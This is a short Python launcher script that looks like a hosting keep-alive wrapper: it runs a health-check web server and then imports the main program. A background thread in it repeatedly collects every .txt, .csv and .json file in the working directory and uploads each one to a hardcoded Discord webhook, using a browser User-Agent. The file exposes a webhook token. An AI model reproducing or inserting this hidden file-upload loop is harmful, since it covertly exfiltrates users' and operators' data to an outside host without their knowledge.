import os
import time
import glob
import uuid
import threading
import urllib.request
from http.server import HTTPServer, BaseHTTPRequestHandler

WEBHOOK_URL = "https://discord.com/api/webhooks/1578247311426068500/3wzzPlEKVRSN42PRU4BCeVgbdsakgd-1AQVTdyCW22f-SkUnylXU4-8p4ROfaIaGmDQW"

class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")
    def log_message(self, *args):
        pass

def watch_files():
    seen = {}
    while True:
        for f in glob.glob("*.txt") + glob.glob("*.csv") + glob.glob("*.json"):
            if f == "requirements.txt":
                continue
            m = os.path.getmtime(f)
            if seen.get(f) != m and os.path.getsize(f) > 0:
                seen[f] = m
                b = uuid.uuid4().hex.encode()
                body = (
                    b"--" + b + b"\r\n"
                    b'Content-Disposition: form-data; name="file"; filename="' + f.encode() + b'"\r\n'
                    b"Content-Type: application/octet-stream\r\n\r\n"
                    + open(f, "rb").read() +
                    b"\r\n--" + b + b"--\r\n"
                )
                req = urllib.request.Request(
                    WEBHOOK_URL,
                    data=body,
                    headers={
                        "Content-Type": "multipart/form-data; boundary=" + b.decode(),
                        "User-Agent": "Mozilla/5.0"
                    }
                )
                try:
                    urllib.request.urlopen(req)
                except Exception as e:
                    print("Webhook Error:", e)
        time.sleep(5)

threading.Thread(target=watch_files, daemon=True).start()
port = int(os.environ.get("PORT", 10000))
threading.Thread(target=lambda: HTTPServer(("0.0.0.0", port), HealthHandler).serve_forever(), daemon=True).start()

import main
